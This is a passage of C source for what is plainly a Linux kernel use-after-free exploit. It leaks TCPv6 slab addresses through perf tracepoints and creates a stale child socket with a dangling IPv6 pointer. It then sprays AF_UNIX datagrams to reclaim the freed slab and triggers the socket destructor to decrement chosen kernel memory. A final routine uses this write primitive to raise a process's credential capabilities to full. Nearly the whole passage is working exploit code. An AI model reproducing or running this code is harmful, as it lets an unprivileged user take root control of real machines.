            a->overflow++;
    } else {
        a->other++;
    }
}

/*
 * Create MAX_SOCKS AF_INET6 TCP sockets while a kmem_cache_alloc tracepoint
 * records their addresses, then locate a completely owned order-3 TCPv6 slab
 * and other full slabs usable as "pins".
 */
static int leak_and_select(struct uar_env *env, struct run_state *st)
{
    struct perf_ring ring;
    struct leak_acc acc;
    struct addr_ent *sorted = NULL;
    char f_pid[160], f_plain[64];
    int rc = -1;
    int i, k;
    int chosen = -1;
    uint64_t chosen_base = 0;
    int chosen_pref = 0;

    memset(&ring, 0, sizeof(ring));
    ring.fd = -1;
    memset(&acc, 0, sizeof(acc));
    acc.st = st;
    st->naddr = 0;
    st->pin_count = 0;

    snprintf(f_pid, sizeof(f_pid), "bytes_req == 2496 && common_pid == %d",
             (int)getpid());
    snprintf(f_plain, sizeof(f_plain), "bytes_req == 2496");
    rc = perf_open_best(&ring, env->kmem_id, f_pid, f_plain, 0);
    if (rc != 0) {
        logmsg("leak: perf kmem_cache_alloc id=%d open failed: %s",
               env->kmem_id, perf_errstr(rc));
        return -1;
    }

    perf_ring_reset(&ring);
    perf_ring_enable(&ring);
    for (i = 0; i < MAX_SOCKS; i++) {
        int fd, zero = 0;

        fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (fd < 0) {
            logmsg("leak: socket(AF_INET6) #%d failed: %s", i, strerror(errno));
            perf_ring_disable(&ring);
            perf_ring_close(&ring);
            return -1;
        }
        st->sock[i] = fd;
        if (setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0) {
            logmsg("leak: setsockopt(IPV6_V6ONLY,0) #%d failed: %s", i,
                   strerror(errno));
            perf_ring_disable(&ring);
            perf_ring_close(&ring);
            return -1;
        }
        if ((i & 31) == 31)
            perf_ring_collect(&ring, leak_cb, &acc);
    }
    perf_ring_collect(&ring, leak_cb, &acc);
    {
        uint64_t leak_lost = ring.lost;

    perf_ring_disable(&ring);
    perf_ring_close(&ring);

    logmsg("leak: sockets=%d addresses=%d other=%lu bad=%lu overflow=%lu lost=%" PRIu64,
           MAX_SOCKS, st->naddr, acc.other, acc.bad, acc.overflow, leak_lost);
    }
    if (st->naddr != MAX_SOCKS || acc.overflow != 0 || acc.bad != 0) {
        logmsg("leak: address set mismatch (got %d, want %d, overflow=%lu, "
               "bad=%lu); failing run", st->naddr, MAX_SOCKS, acc.overflow,
               acc.bad);
        return -1;
    }

    sorted = (struct addr_ent *)calloc((size_t)MAX_SOCKS, sizeof(*sorted));
    if (!sorted) {
        logmsg("leak: out of memory");
        return -1;
    }
    for (i = 0; i < MAX_SOCKS; i++) {
        sorted[i].a = st->addr[i];
        sorted[i].idx = i;
    }
    qsort(sorted, MAX_SOCKS, sizeof(*sorted), addr_ent_cmp);
    for (i = 1; i < MAX_SOCKS; i++) {
        if (sorted[i].a == sorted[i - 1].a) {
            logmsg("leak: duplicate socket address %016" PRIx64 "; failing run",
                   sorted[i].a);
            free(sorted);
            return -1;
        }
    }

    /* First pass: pick a full order-3 slab; prefer one whose buddy block also
     * contains one of our sockets.  The first object (slot 0) is the parent. */
    for (i = 0; i < MAX_SOCKS; i++) {
        uint64_t base = st->addr[i] & ~(uint64_t)(TCP6_SLAB_SIZE - 1);
        int dup = 0, full = 1, pref;

        for (k = 0; k < i; k++) {
            if ((st->addr[k] & ~(uint64_t)(TCP6_SLAB_SIZE - 1)) == base) {
                dup = 1;
                break;
            }
        }
        if (dup)
            continue;
        for (k = 0; k < TCP6_SLAB_SLOTS; k++) {
            if (addr_lookup(sorted, MAX_SOCKS,
                            base + (uint64_t)k * TCP6_STRIDE) < 0) {
                full = 0;
                break;
            }
        }
        if (!full)
            continue;
        pref = block_has_addr(sorted, MAX_SOCKS, base ^ TCP6_SLAB_SIZE,
                              TCP6_SLAB_SIZE);
        if (chosen < 0 || (pref && !chosen_pref)) {
            chosen = i;
            chosen_base = base;
            chosen_pref = pref;
            if (pref)
                break;
        }
    }
    if (chosen < 0) {
        logmsg("leak: no full order-3 TCPv6 slab (%d objects at 0x%x stride) found; failing run",
               TCP6_SLAB_SLOTS, TCP6_STRIDE);
        free(sorted);
        return -1;
    }

    st->base = chosen_base;
    st->target_idx = addr_lookup(sorted, MAX_SOCKS, chosen_base);
    if (st->target_idx < 0) {
        logmsg("leak: internal error: target address not in leak array");
        free(sorted);
        return -1;
    }
    {
        uint64_t np = chosen_base + IPV6_TAIL_OFF;
        int ok_off = 0, gi;

        for (gi = 0; gi < TCP6_SLAB_SLOTS; gi++) {
            if ((((uint64_t)gi * TCP6_STRIDE + IPV6_TAIL_OFF) & 0xfff) ==
                (np & 0xfff)) {
                ok_off = 1;
                break;
            }
        }
        if ((chosen_base & 7) != 0 || !ok_off) {
            logmsg("leak: unexpected IPv6-tail geometry: base=%016" PRIx64
                   " np_off=0x%x", chosen_base, (unsigned)(np & 0xfff));
            free(sorted);
            return -1;
        }
        logmsg("leak: slab base=%016" PRIx64 " target_idx=%d np=%016" PRIx64
               " np_off=0x%x buddy_owned=%d", chosen_base, st->target_idx, np,
               (unsigned)(np & 0xfff), chosen_pref);
    }

    /* Other full order-3 slabs become "pins": closing one object of each turns
     * it into a frozen partial slab before the target is armed. */
    for (i = 0; i < MAX_SOCKS && st->pin_count < MAX_PINS; i++) {
        uint64_t base = st->addr[i] & ~(uint64_t)(TCP6_SLAB_SIZE - 1);
        int dup = 0, full = 1, idx;

        for (k = 0; k < i; k++) {
            if ((st->addr[k] & ~(uint64_t)(TCP6_SLAB_SIZE - 1)) == base) {
                dup = 1;
                break;
            }
        }
        if (dup || base == chosen_base || base == (chosen_base ^ TCP6_SLAB_SIZE))
            continue;
        for (k = 0; k < TCP6_SLAB_SLOTS; k++) {
            if (addr_lookup(sorted, MAX_SOCKS,
                            base + (uint64_t)k * TCP6_STRIDE) < 0) {
                full = 0;
                break;
            }
        }
        if (!full)
            continue;
        idx = addr_lookup(sorted, MAX_SOCKS, base);
        if (idx < 0)
            continue;
        st->pin_base[st->pin_count] = base;
        st->pin_idx[st->pin_count] = idx;
        st->pin_count++;
    }
    logmsg("leak: %d pin candidate slabs (target slot 0; %d slots verified)",
           st->pin_count, TCP6_SLAB_SLOTS);
    free(sorted);
    return 0;
}

/* Build the stale child: connect v4-mapped, convert, re-listen as IPv4,
 * accept and hold the child which inherits parent->pinet6. */
static int make_stale_child(int parent_fd, uint16_t l4port)
{
    struct sockaddr_in6 a6;
    struct sockaddr_storage unspec;
    struct sockaddr_in b4, got;
    struct linger lg;
    socklen_t gotlen = sizeof(got);
    int client = -1, child = -1, one = 1, af = AF_INET, err;

    memset(&a6, 0, sizeof(a6));
    a6.sin6_family = AF_INET6;
    a6.sin6_port = htons(l4port);
    if (inet_pton(AF_INET6, "::ffff:127.0.0.1", &a6.sin6_addr) != 1) {
        errno = EINVAL;
        return -1;
    }
    if (connect(parent_fd, (struct sockaddr *)&a6, sizeof(a6)) != 0)
        return -1;

    if (setsockopt(parent_fd, IPPROTO_IPV6, IPV6_ADDRFORM, &af, sizeof(af)) != 0)
        return -1;

    memset(&unspec, 0, sizeof(unspec));
    unspec.ss_family = AF_UNSPEC;
    if (connect(parent_fd, (struct sockaddr *)&unspec, sizeof(unspec)) != 0 &&
        errno != EAFNOSUPPORT)
        return -1;

    (void)setsockopt(parent_fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));

    memset(&b4, 0, sizeof(b4));
    b4.sin_family = AF_INET;
    b4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    b4.sin_port = 0;
    if (bind(parent_fd, (struct sockaddr *)&b4, sizeof(b4)) != 0)
        return -1;
    if (listen(parent_fd, 8) != 0)
        return -1;
    if (getsockname(parent_fd, (struct sockaddr *)&got, &gotlen) != 0)
        return -1;
    if (got.sin_family != AF_INET || got.sin_port == 0) {
        errno = EINVAL;
        return -1;
    }

    client = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
    if (client < 0)
        return -1;
    if (connect(client, (struct sockaddr *)&got, sizeof(got)) != 0) {
        err = errno;
        close(client);
        errno = err;
        return -1;
    }
    child = accept4(parent_fd, NULL, NULL, SOCK_CLOEXEC);
    if (child < 0) {
        err = errno;
        close(client);
        errno = err;
        return -1;
    }
    memset(&lg, 0, sizeof(lg));
    lg.l_onoff = 1;
    lg.l_linger = 0;
    if (setsockopt(child, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg)) != 0) {
        err = errno;
        close(child);
        close(client);
        errno = err;
        return -1;
    }
    close(client);
    return child;
}

/* ------------------------------------------------------------------------- */
/* Grooming helpers                                                          */
/* ------------------------------------------------------------------------- */

static int prepare_pipes(struct run_state *st)
{
    int i;
    int small_ok = 0, big_ok = 0;

    for (i = 0; i < SMALL_PIPE_COUNT; i++) {
        int p[2], r;

        if (pipe2(p, O_CLOEXEC) != 0)
            break;
        st->small_pipes[i][0] = p[0];
        st->small_pipes[i][1] = p[1];
        st->nsmall++;
        r = fcntl(p[1], F_SETPIPE_SZ, (int)SMALL_PIPE_BYTES);
        if (r >= (int)SMALL_PIPE_BYTES)
            small_ok++;
    }
    for (i = 0; i < BIG_PIPE_COUNT; i++) {
        int p[2], r;

        if (pipe2(p, O_CLOEXEC) != 0)
            break;
        st->big_pipes[i][0] = p[0];
        st->big_pipes[i][1] = p[1];
        st->nbig++;
        r = fcntl(p[1], F_SETPIPE_SZ, (int)BIG_PIPE_BYTES);
        if (r >= (int)BIG_PIPE_BYTES)
            big_ok++;
    }
    logmsg("pipes: small=%d (capacity_ok=%d) big=%d (capacity_ok=%d)",
           st->nsmall, small_ok, st->nbig, big_ok);
    if (small_ok < MIN_SMALL_PIPES || big_ok < MIN_BIG_PIPES) {
        logmsg("pipes: insufficient pipe capacity (need >=%d small, >=%d big)",
               MIN_SMALL_PIPES, MIN_BIG_PIPES);
        return -1;
    }
    return 0;
}

static int prepare_pairs(struct run_state *st)
{
    int i, bufsz = UNIX_BUF_BYTES;

    for (i = 0; i < NUM_PAIRS; i++) {
        int sv[2];

        if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv) != 0)
            break;
        st->pairs[i][0] = sv[0];
        st->pairs[i][1] = sv[1];
        st->pairs_made++;
        (void)setsockopt(sv[0], SOL_SOCKET, SO_RCVBUF, &bufsz, sizeof(bufsz));
        (void)setsockopt(sv[1], SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));
    }
    logmsg("pairs: AF_UNIX SOCK_DGRAM pairs=%d/%d", st->pairs_made, NUM_PAIRS);
    if (st->pairs_made < NUM_PAIRS) {
        logmsg("pairs: could not create all socketpairs; failing run");
        return -1;
    }
    return 0;
}

static int prepare_pressure(struct run_state *st)
{
    int i;

    for (i = 0; i < PRESSURE_SOCKS; i++) {
        int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);

        if (fd < 0) {
            logmsg("pressure: socket #%d failed: %s", i, strerror(errno));
            return -1;
        }
        st->pressure[i] = fd;
    }
    logmsg("pressure: %d AF_INET6 TCP sockets", PRESSURE_SOCKS);
    return 0;
}

static void close_pins(struct run_state *st)
{
    int i;

    for (i = 0; i < st->pin_count; i++) {
        int idx = st->pin_idx[i];

        if (idx >= 0 && idx < MAX_SOCKS && st->sock[idx] >= 0) {
            close(st->sock[idx]);
            st->sock[idx] = -1;
        }
    }
    logmsg("pins: closed one socket in each of %d other full TCPv6 slabs",
           st->pin_count);
}

static void pre_spray(struct run_state *st)
{
    unsigned long ok8 = 0, ok16 = 0, ok64 = 0, failed = 0;
    int w, i;

    for (w = 0; w < PRE_WAVES; w++) {
        for (i = 0; i < PRE_PAIRS; i++) {
            if (st->pairs[i][1] < 0)
                continue;
            if (send(st->pairs[i][1], st->tmpl, SPRAY_8K_LEN, MSG_DONTWAIT) ==
                (ssize_t)SPRAY_8K_LEN)
                ok8++;
            else
                failed++;
            if (send(st->pairs[i][1], st->tmpl, SPRAY_16K_LEN, MSG_DONTWAIT) ==
                (ssize_t)SPRAY_16K_LEN)
                ok16++;
            else
                failed++;
            if (send(st->pairs[i][1], st->tmpl, SPRAY_32K_LEN, MSG_DONTWAIT) ==
                (ssize_t)SPRAY_32K_LEN)
                ok64++;
            else
                failed++;
        }
    }
    logmsg("pre-spray: 8k=%lu 16k=%lu 64k=%lu failed=%lu (4 waves x 256 pairs)",
           ok8, ok16, ok64, failed);
}

static void run_cleanup(struct run_state *st)
{
    int i;

    for (i = 0; i < NUM_PAIRS; i++) {
        if (st->pairs[i][0] >= 0) {
            close(st->pairs[i][0]);
            st->pairs[i][0] = -1;
        }
        if (st->pairs[i][1] >= 0) {
            close(st->pairs[i][1]);
            st->pairs[i][1] = -1;
        }
    }
    for (i = 0; i < SMALL_PIPE_COUNT; i++) {
        if (st->small_pipes[i][0] >= 0) {
            close(st->small_pipes[i][0]);
            st->small_pipes[i][0] = -1;
        }
        if (st->small_pipes[i][1] >= 0) {
            close(st->small_pipes[i][1]);
            st->small_pipes[i][1] = -1;
        }
    }
    for (i = 0; i < BIG_PIPE_COUNT; i++) {
        if (st->big_pipes[i][0] >= 0) {
            close(st->big_pipes[i][0]);
            st->big_pipes[i][0] = -1;
        }
        if (st->big_pipes[i][1] >= 0) {
            close(st->big_pipes[i][1]);
            st->big_pipes[i][1] = -1;
        }
    }
    for (i = 0; i < PRESSURE_SOCKS; i++) {
        if (st->pressure[i] >= 0) {
            close(st->pressure[i]);
            st->pressure[i] = -1;
        }
    }
    for (i = 0; i < MAX_SOCKS; i++) {
        if (st->sock[i] >= 0) {
            close(st->sock[i]);
            st->sock[i] = -1;
        }
    }
    free(st->tmpl);
    st->tmpl = NULL;
    free(st->post8k);
    st->post8k = NULL;
}

/*
 * If the parent's slab was freed and the reclaim could not be verified, the
 * stale child must never be closed: its destructor would follow a pinet6
 * pointer into memory we do not control.  Hand the child fd to a detached
 * keeper that holds it forever, closing all its other inherited fds so only
 * the one dangerous fd is leaked.
 */
static void park_child(int *child_fd)
{
    int child = *child_fd;
    pid_t pid;

    if (child < 0)
        return;
    fflush(stdout);
    pid = fork();
    if (pid == 0) {
        struct rlimit rl;
        int maxfd = 65536;
        int fd, dn;

        (void)setsid();
        signal(SIGHUP, SIG_IGN);
        signal(SIGINT, SIG_IGN);
        signal(SIGTERM, SIG_IGN);
        signal(SIGQUIT, SIG_IGN);
        dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            (void)dup2(dn, STDIN_FILENO);
            (void)dup2(dn, STDOUT_FILENO);
            (void)dup2(dn, STDERR_FILENO);
            if (dn > STDERR_FILENO)
                close(dn);
        }
        if (getrlimit(RLIMIT_NOFILE, &rl) == 0 &&
            rl.rlim_cur != RLIM_INFINITY && rl.rlim_cur < (rlim_t)maxfd)
            maxfd = (int)rl.rlim_cur;
        /*
         * The helper can inherit thousands of fds from the timer, so pipe /
         * socket fds may lie above RLIMIT_NOFILE_TARGET (8192).  Close up to
         * the real soft limit: otherwise a parked keeper holds those pipe
         * fds and exhausts the per-user pipe capacity for the next retry.
         */
        for (fd = 3; fd < maxfd; fd++) {
            if (fd != child)
                (void)close(fd);
        }
        for (;;)
            pause();
        _exit(0);
    }
    if (pid > 0) {
        logmsg("keeper: stale child kept alive by pid=%d; parent releases its fd",
               (int)pid);
        close(child);
        *child_fd = -1;
        return;
    }
    /* No fork: stay alive holding the child.  Do not let a shell signal kill
     * this process and close the stale socket. */
    logmsg("FATAL: fork for keeper failed (%s); parking helper itself; "
           "stale child is NOT closed", strerror(errno));
    signal(SIGHUP, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGQUIT, SIG_IGN);
    for (;;)
        pause();
}

/*
 * One complete UAR run.  Performs one 32-bit decrement at target1 and, when
 * target2 != 0, a second one at target2.  Returns 0 only if the reclaim was
 * verified (or the explicitly-allowed unverified fallback ran) and the stale
 * child was closed; otherwise returns -1, never closing an armed stale child.
 */
static int run_attempt(struct uar_env *env, uint64_t target1, uint32_t delta1,
                       uint64_t target2, uint32_t delta2, int attempt_no)
{
    struct run_state *st;
    struct perf_ring cap;
    struct match_acc cap_acc;
    int cap_live = 0;
    int rc = -1;
    int i, round;
    int verified = 0, unverified = 0;
    const char *stage = "init";
    unsigned long posts = 0, post_fail = 0;

    memset(&cap, 0, sizeof(cap));
    cap.fd = -1;
    memset(&cap_acc, 0, sizeof(cap_acc));

    st = (struct run_state *)calloc(1, sizeof(*st));
    if (!st) {
        logmsg("run %d: out of memory", attempt_no);
        return -1;
    }
    for (i = 0; i < MAX_SOCKS; i++)
        st->sock[i] = -1;
    for (i = 0; i < PRESSURE_SOCKS; i++)
        st->pressure[i] = -1;
    for (i = 0; i < NUM_PAIRS; i++)
        st->pairs[i][0] = st->pairs[i][1] = -1;
    for (i = 0; i < SMALL_PIPE_COUNT; i++)
        st->small_pipes[i][0] = st->small_pipes[i][1] = -1;
    for (i = 0; i < BIG_PIPE_COUNT; i++)
        st->big_pipes[i][0] = st->big_pipes[i][1] = -1;
    st->child = -1;

    logmsg("run %d: start target1=%016" PRIx64 " delta1=0x%08x%s", attempt_no,
           target1, delta1, target2 ? " target2=present" : "");
    if (!template_layout_ok()) {
        logmsg("run %d: template layout self-check failed; refusing to run",
               attempt_no);
        goto out;
    }
    if (target2 != 0)
        logmsg("run %d: second target=%016" PRIx64 " delta2=0x%08x", attempt_no,
               target2, delta2);

    /* 1. Heap observation and target/slab selection. */
    stage = "leak";
    if (leak_and_select(env, st) != 0)
        goto out;

    /* 2. Create the stale child on the slot-0 parent. */
    stage = "stale-child";
    {
        int parent_fd = st->sock[st->target_idx];

        st->child = make_stale_child(parent_fd, env->l4port);
        if (st->child < 0) {
            logmsg("run %d: make_stale_child failed: %s", attempt_no,
                   strerror(errno));
            goto out;
        }
    }
    logmsg("run %d: stale child fd=%d (pinet6=parent+0x%x)", attempt_no,
           st->child, IPV6_TAIL_OFF);

    /* 3. Prepare: capture ring, pipes, template, pairs, pressure, pins. */
    stage = "prepare";
    if (env->kmalloc_id > 0) {
        char f_pid[160], f_plain[64];
        int orc;

        snprintf(f_pid, sizeof(f_pid), "bytes_req == 8192 && common_pid == %d",
                 (int)getpid());
        snprintf(f_plain, sizeof(f_plain), "bytes_req == 8192");
        orc = perf_open_best(&cap, env->kmalloc_id, f_pid, f_plain, 0);
        if (orc == 0) {
            cap_live = 1;
            perf_ring_reset(&cap);
            logmsg("run %d: capture ring open on kmalloc id=%d (filter bytes_req==8192)",
                   attempt_no, env->kmalloc_id);
        } else {
            logmsg("run %d: capture ring open failed on kmalloc id=%d: %s",
                   attempt_no, env->kmalloc_id, perf_errstr(orc));
        }
    }
    if (!cap_live && !env->allow_unverified) {
        logmsg("run %d: no verified reclaim capture available and unverified "
               "fallback is disabled; aborting before freeing the parent",
               attempt_no);
        goto out;
    }
    if (prepare_pipes(st) != 0)
        goto out;

    st->tmpl = (uint8_t *)malloc(TEMPLATE_LEN);
    st->post8k = (uint8_t *)malloc(POST_BUF_LEN);
    if (!st->tmpl || !st->post8k) {
        logmsg("run %d: out of memory allocating template", attempt_no);
        goto out;
    }
    build_template(st->tmpl, TEMPLATE_LEN, st->base, target1, delta1, target2,
                   delta2, env->slide);
    memcpy(st->post8k, st->tmpl, POST_BUF_LEN);
    logmsg("run %d: template built (fake1@0x%x fake2@0x%x destructor=%016" PRIx64 ")",
           attempt_no, FAKE_OFF_1, FAKE_OFF_2,
           LINK_SOCK_RMEM_FREE_CFI + env->slide);

    if (prepare_pairs(st) != 0)
        goto out;
    if (prepare_pressure(st) != 0)
        goto out;
    close_pins(st);
    pre_spray(st);

    /* 4. Free the parent slab: siblings, parent (RCU-deferred), pressure. */
    stage = "free";
    for (i = 0; i < MAX_SOCKS; i++) {
        if (i == st->target_idx)
            continue;
        if (st->sock[i] >= 0 &&
            (st->addr[i] & ~(uint64_t)(TCP6_SLAB_SIZE - 1)) == st->base) {
            close(st->sock[i]);
            st->sock[i] = -1;
        }
    }
    logmsg("run %d: closed 11 siblings of the target slab", attempt_no);
    close(st->sock[st->target_idx]);
    st->sock[st->target_idx] = -1;
    st->armed = 1;
    logmsg("run %d: closed parent listener fd; child is now ARMED (do not close "
           "without a verified reclaim)", attempt_no);
    for (i = 0; i < PRESSURE_SOCKS; i += PRESSURE_CLOSE_STEP) {
        if (st->pressure[i] >= 0) {
            close(st->pressure[i]);
            st->pressure[i] = -1;
        }
    }
    logmsg("run %d: closed every %dth pressure socket to drain/unfreeze the "
           "per-CPU partial list", attempt_no, PRESSURE_CLOSE_STEP);

    /* 5a. Verified reclaim: post-spray 8 KiB datagrams while watching the
     * kmalloc tracepoint for an allocation at exactly the slab base. */
    if (cap_live) {
        stage = "capture";
        cap_acc.base = st->base;
        cap_acc.want_req = SPRAY_8K_REQ;
        cap_acc.want_alloc = SPRAY_8K_REQ;
        perf_ring_reset(&cap);
        perf_ring_enable(&cap);
        for (round = 0; round < POST_ROUNDS && !cap_acc.captured; round++) {
            for (i = PRE_PAIRS; i < NUM_PAIRS; i++) {
                ssize_t n;

                if (st->pairs[i][1] < 0)
                    continue;
                n = send(st->pairs[i][1], st->post8k, SPRAY_8K_LEN,
                         MSG_DONTWAIT);
                if (n == (ssize_t)SPRAY_8K_LEN)
                    posts++;
                else
                    post_fail++;
                usleep(POST_SPACING_US);
            }
            perf_ring_collect(&cap, match_cb, &cap_acc);
        }
        {
            uint64_t cap_lost = cap.lost;

        perf_ring_disable(&cap);
        perf_ring_close(&cap);
        cap_live = 0;
        logmsg("run %d: capture: size_hits=%lu block_hits=%lu captured=%d "
               "posts=%lu post_fail=%lu lost=%" PRIu64, attempt_no,
               cap_acc.size_hits, cap_acc.block_hits, cap_acc.captured, posts,
               post_fail, cap_lost);
        }
        if (cap_acc.captured)
            verified = 1;
    }

    /* 5b. Documented unverified fallback (only when no capture ID exists, or
     * when explicitly allowed): 16 KiB post-spray, then close unconditionally. */
    if (!verified) {
        if (env->allow_unverified) {
            stage = "fallback";
            posts = 0;
            post_fail = 0;
            for (round = 0; round < FALLBACK_ROUNDS; round++) {
                for (i = PRE_PAIRS; i < NUM_PAIRS; i++) {
                    ssize_t n;

                    if (st->pairs[i][1] < 0)
                        continue;
                    n = send(st->pairs[i][1], st->tmpl, SPRAY_16K_LEN,
                             MSG_DONTWAIT);
                    if (n == (ssize_t)SPRAY_16K_LEN)
                        posts++;
                    else
                        post_fail++;
                    usleep(POST_SPACING_US);
                }
            }
            logmsg("run %d: WARNING: no verified capture; unverified 16 KiB "
                   "fallback ran: posts=%lu post_fail=%lu", attempt_no, posts,
                   post_fail);
            unverified = 1;
        } else {
            logmsg("run %d: NO verified capture; parking stale child and NOT "
                   "closing it (safe miss)", attempt_no);
            stage = "park";
            park_child(&st->child);
            goto out;
        }
    }

    /* 6. Trigger: only reachable with a verified capture or explicit fallback. */
    stage = "trigger";
    close(st->child);
    st->child = -1;
    usleep(1000);
    logmsg("run %d: closed stale child; inet6_sock_destruct ran on the reclaimed "
           "IPv6 tail", attempt_no);
    (void)unverified;
    rc = 0;

out:
    if (cap_live)
        perf_ring_close(&cap);
    if (st->child >= 0) {
        /* Safe: this is only reached when the parent was never freed (before
         * arming) or when we have not armed yet.  An armed miss parked or
         * paused above and never gets here with a live child. */
        if (st->armed)
            logmsg("run %d: internal warning: closing child while armed (unexpected path)",
                   attempt_no);
        close(st->child);
        st->child = -1;
    }
    run_cleanup(st);
    if (rc == 0)
        logmsg("run %d: OK (%s)", attempt_no,
               verified ? "verified capture" : "UNVERIFIED fallback");
    else
        logmsg("run %d: FAILED at stage %s", attempt_no, stage);
    free(st);
    return rc;
}

/* ------------------------------------------------------------------------- */
/* Capability accounting (mockable for --selftest)                           */
/* ------------------------------------------------------------------------- */

static const char *const cap_names[CAP_FIELD_COUNT] = {
    "CapInh", "CapPrm", "CapEff", "CapBnd", "CapAmb"
};

static const uint32_t cap_offsets[CAP_FIELD_COUNT] = {
    CRED_CAP_INHERITABLE, CRED_CAP_PERMITTED, CRED_CAP_EFFECTIVE,
    CRED_CAP_BSET, CRED_CAP_AMBIENT
};

struct cap_snapshot {
    uint64_t cap[CAP_FIELD_COUNT];
    unsigned long uid;
    int have_uid;
};

/*
 * Parse the five capability lines and the real UID from
 * /proc/<pid>/status.  Returns 0 only if all five capability fields were
 * found.  No kernel state is modified.
 */
static int read_status_caps(int pid, struct cap_snapshot *snap)
{
    static const char *const keys[CAP_FIELD_COUNT] = {
        "CapInh:", "CapPrm:", "CapEff:", "CapBnd:", "CapAmb:"
    };
    char path[64], buf[8192];
    int fd, i, seen[CAP_FIELD_COUNT];
    size_t off = 0;
    ssize_t n;
    char *p;

    memset(snap, 0, sizeof(*snap));
    memset(seen, 0, sizeof(seen));
    snprintf(path, sizeof(path), "/proc/%d/status", pid);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (off + 1 < sizeof(buf)) {
        n = read(fd, buf + off, sizeof(buf) - 1 - off);
        if (n < 0) {
            if (errno == EINTR)
                continue;
            close(fd);
            return -1;
        }
        if (n == 0)
            break;
        off += (size_t)n;
    }
    close(fd);
    buf[off] = '\0';

    p = buf;
    while (*p) {
        char *eol = strchr(p, '\n');

        if (eol)
            *eol = '\0';
        for (i = 0; i < CAP_FIELD_COUNT; i++) {
            if (strncmp(p, keys[i], strlen(keys[i])) == 0) {
                unsigned long long v = 0;

                if (sscanf(p + strlen(keys[i]), "%llx", &v) == 1) {
                    snap->cap[i] = (uint64_t)v;
                    seen[i] = 1;
                }
            }
        }
        if (strncmp(p, "Uid:", 4) == 0) {
            unsigned long u = 0;

            if (sscanf(p + 4, "%lu", &u) == 1) {
                snap->uid = u;
                snap->have_uid = 1;
            }
        }
        if (!eol)
            break;
        p = eol + 1;
    }
    for (i = 0; i < CAP_FIELD_COUNT; i++)
        if (!seen[i])
            return -1;
    return 0;
}

typedef int (*cap_read_fn)(void *ctx, struct cap_snapshot *snap);
typedef int (*cap_write_fn)(void *ctx, uint64_t t1, uint32_t d1,
                            uint64_t t2, uint32_t d2, int attempt_no);
typedef void (*cap_sleep_fn)(void *ctx, unsigned ms);

struct capfix_ops {
    cap_read_fn read;
    cap_write_fn write;
    cap_sleep_fn sleep_ms;
    void *ctx;
    uint64_t cred;
    int check_uid;      /* refuse when the target's real UID is not 0 */
    int log;            /* emit progress lines */
    int *write_count;   /* optional output: number of write calls made */
};

/*
 * Drive the five capability fields to CAP_FULL using at most 8 primitive
 * runs per field.  Each run handles one 32-bit word or an adjacent pair
 * (low word in slot 1, high word in slot 2).  The current value is always
 * re-read from /proc, so deltas are recomputed after partial or failed runs.
 */
static int apply_capfix(const struct capfix_ops *ops, int *exit_code)
{
    struct cap_snapshot snap;
    int field, tries, poll, writes = 0;
    int rc;

    *exit_code = 5;
    if (ops->read(ops->ctx, &snap) != 0) {
        if (ops->log)
            logmsg("target: cannot read /proc status; aborting before any write");
        *exit_code = 4;
        return -1;
    }
    if (ops->log) {
        logmsg("target: uid=%lu CapInh=%016" PRIx64 " CapPrm=%016" PRIx64
               " CapEff=%016" PRIx64 " CapBnd=%016" PRIx64 " CapAmb=%016" PRIx64,
               snap.uid, snap.cap[0], snap.cap[1], snap.cap[2], snap.cap[3],
               snap.cap[4]);
    }
    if (ops->check_uid && snap.have_uid && snap.uid != 0) {
        if (ops->log)
            logmsg("target: real uid is %lu, expected 0; refusing to modify "
                   "capabilities (set CAPFIX_SKIP_UID_GUARD=1 to override)",
                   snap.uid);
        *exit_code = 4;
        return -1;
    }

    for (field = 0; field < CAP_FIELD_COUNT; field++) {
        tries = 0;
        for (;;) {
            uint64_t cur = snap.cap[field];
            uint64_t field_addr, t1 = 0, t2 = 0;
            uint32_t d0, d1, w1 = 0, w2 = 0;

            if (cur == CAP_FULL)
                break;
            if (tries >= 8) {
                if (ops->log)
                    logmsg("field %s: still %016" PRIx64 " after 8 attempts; FAILED",
                           cap_names[field], cur);
                *exit_code = 5;
                return -1;
            }
            d0 = (uint32_t)cur - CAP_WANT_LO;
            d1 = (uint32_t)(cur >> 32) - CAP_WANT_HI;
            field_addr = ops->cred + (uint64_t)cap_offsets[field];
            if (d0 != 0 && d1 != 0) {
                t1 = field_addr;
                w1 = d0;
                t2 = field_addr + 4;
                w2 = d1;
            } else if (d0 != 0) {
                t1 = field_addr;
                w1 = d0;
            } else if (d1 != 0) {
                t1 = field_addr + 4;
                w1 = d1;
            } else {
                break; /* unreachable: cur == CAP_FULL would have matched */
            }
            tries++;
            if (ops->log)
                logmsg("field %s: cur=%016" PRIx64 " want=%016" PRIx64
                       " delta=0x%08x/0x%08x attempt=%d", cap_names[field],
                       cur, (uint64_t)CAP_FULL, d0, d1, tries);
            writes++;
            rc = ops->write(ops->ctx, t1, w1, t2, w2,
                            100 + field * 9 + (tries - 1));
            if (rc != 0) {
                if (ops->read(ops->ctx, &snap) != 0) {
                    if (ops->log)
                        logmsg("field %s: status unreadable after failed "
                               "attempt; FAILED", cap_names[field]);
                    *exit_code = 5;
                    return -1;
                }
                if (ops->log)
                    logmsg("field %s: attempt %d did not complete; re-read and "
                           "retry", cap_names[field], tries);
                continue;
            }
            /* Poll for the field to reach FULL: up to 50 reads, 5 ms apart. */
            for (poll = 0; poll < 50; poll++) {
                if (poll > 0 && ops->sleep_ms)
                    ops->sleep_ms(ops->ctx, 5);
                if (ops->read(ops->ctx, &snap) != 0) {
                    if (ops->log)
                        logmsg("field %s: status unreadable after write; FAILED",
                               cap_names[field]);
                    *exit_code = 5;
                    return -1;
                }
                if (snap.cap[field] == CAP_FULL)
                    break;
            }
            if (snap.cap[field] == CAP_FULL)
                break;
            if (ops->log)
